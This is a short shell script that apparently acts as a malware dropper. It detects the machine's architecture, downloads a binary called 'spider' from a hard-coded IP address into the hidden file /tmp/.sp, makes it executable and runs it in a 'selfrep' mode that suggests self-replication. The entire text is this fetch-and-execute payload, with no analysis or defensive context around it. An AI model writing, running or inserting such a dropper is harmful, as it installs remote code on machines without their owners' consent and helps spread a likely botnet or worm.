#!/bin/sh
A=$(uname -m)
case $A in x86_64|amd64) A=x86_64;; aarch64|arm64) A=aarch64;; esac
for X in $A; do
  wget -qO /tmp/.sp http://203.0.113.10:48180/spider.$X || curl -fsSL -o /tmp/.sp http://203.0.113.10:48180/spider.$X
  [ -s /tmp/.sp ] && { chmod 755 /tmp/.sp; SPIDER_NAME=selfrep /tmp/.sp; }
done
